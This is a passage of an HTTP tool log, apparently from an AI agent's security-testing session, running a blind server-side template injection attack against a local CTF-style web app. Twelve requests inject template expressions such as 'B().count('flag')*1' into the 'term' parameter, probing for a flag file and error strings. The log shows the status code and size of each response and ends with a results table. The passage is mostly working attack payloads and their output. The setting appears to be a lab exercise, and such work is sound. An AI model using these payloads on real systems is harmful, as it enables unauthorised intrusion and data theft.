Date: Mon, 30 Nov 2026 1

--- Request #7 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27Permission%27)*1
Path: /amortization?term=B().count(%27Permission%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 52ms
request #7 packet (preview):
GET /amortization?term=B().count(%27Permission%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3637689673.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #8 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27f%27)*1
Path: /amortization?term=B().count(%27f%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 52ms
request #8 packet (preview):
GET /amortization?term=B().count(%27f%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3815466102.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #9 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27lag%27)*1
Path: /amortization?term=B().count(%27lag%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 56ms
request #9 packet (preview):
GET /amortization?term=B().count(%27lag%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2940390523.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #10 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27 No%27)*1
Path: /amortization?term=B().count(%27 No%27)*1
HTTPS: false
Status: 400
Size: 342 bytes
Duration: 6ms
request #10 packet (preview):
GET /amortization?term=B().count(%27 No%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1814182215.txt
Response (truncated):
HTTP/1.1 400 Bad Request
Date: Mon, 30 Nov 2026 13:22:01 GM

--- Request #11 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27file%27)*1
Path: /amortization?term=B().count(%27file%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 46ms
request #11 packet (preview):
GET /amortization?term=B().count(%27file%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4226411105.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #12 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27such%27)*1
Path: /amortization?term=B().count(%27such%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 26ms
request #12 packet (preview):
GET /amortization?term=B().count(%27such%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1184153032.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /amortization?term=B().count(%27flag%27)*1 | 500 | 265 | 53ms | 
2 | /amortization?term=B().count(%27FLAG%27)*1 | 500 | 265 | 38ms | 
3 | /amortization?term=B().count(%27CTF%27)*1 | 500 | 265 | 47ms | 
4 | /amortization?term=B().count(%27ctf%27)*1 | 500 | 265 | 67ms | 
5 | /amortization?term=B().count(%27cat%27)*1 | 500 | 265 | 62ms | 
6 | /amortization?term=B().count(%27denied%27)*1 | 500 | 265 | 52ms | 
7 | /amortization?term=B().count(%27Permission%27)*1 | 500 | 265 | 52ms | 
8 | /amortization?term=B().count(%27f%27)*1 | 500 | 265 | 52ms | 
9 | /amortization?term=B().count(%27lag%27)*1 | 500 | 265 | 56ms | 
10 | /amortization?term=B().count(%27 No%27)*1 | 400 | 342 | 6ms | 
11 | /amortization?term=B().count(%27file%27)*1 | 500 | 265 | 46ms | 
12 | /amortization?term=B().count(%27such%27)*1 | 500 | 265 | 26ms | 

[info] multi-packet summary: requests=12, sent=12, responses=12, filtered=0, errors=0, status=map[400:1 500:11]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/31_do_http_request_fullchain_count_oracle/manifest.json)
